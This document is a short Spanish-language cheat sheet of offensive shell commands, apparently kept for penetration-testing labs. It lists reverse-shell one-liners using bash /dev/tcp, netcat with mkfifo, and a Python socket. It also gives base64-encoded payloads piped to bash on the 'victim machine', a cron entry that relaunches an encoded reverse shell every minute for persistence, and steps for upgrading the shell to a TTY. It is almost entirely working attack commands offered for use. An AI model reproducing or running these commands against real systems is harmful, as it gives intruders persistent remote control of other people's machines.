Tratamientos 



script /dev/null -c bash

ctrl z 

stty raw -echo; fg 

reset xterm 

stty rows 44 columns 184 

expórt TERM=xterm

---

Atacante:

::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::
echo 'bash -i >& /dev/tcp/10.10.15.194/4444 0>&1' | base64

rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.15.194 4444 >/tmp/f

python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.15.194",4442));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

bash -c 'bash -i >& /dev/tcp/10.10.15.194/4444 0>&1'
::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::

-------------------------------------
nc -lvnp
-------------------------------------
Maquina victima:


::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::
echo 'YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNS4xOTQvNDQ0NCAwPiYx' | base64 -d | bash
::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::

para ganar persistencia no importa que, se podria usar una tare cron al momento de iniciar, unicamente estarias a la escucha por un puerto determinado
esto debe ser con la misma ip, debido a que el hash es distinto por cada ip privada, publica,suerte :)


::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::
echo '* * * * * echo 'YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEwMC4zMy80NDQ0IDA+JjEK' | base64 -d | bash' > /tmp/mycron.sh 
crontab /tmp/mycron.sh
::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::


-------------------------------------------
 UPGRADE DE SHELL (reverse shell dumb → TTY)
-------------------------------------------

python3 -c 'import pty;pty.spawn("/bin/bash")'

Ctrl+z 

stty raw -echo; fg
export TERM=xterm
export SHELL=bash


___________________________________________________________________________________________

.gif 


echo -n '/bin/bash -i >& /dev/tcp/172.17.0.1/4646 0>&1' | base64  

L2Jpbi9iYXNoIC1pID4mIC9kZXYvdGNwLzE3Mi4xNy4wLjEvNDY0NiAwPiYx






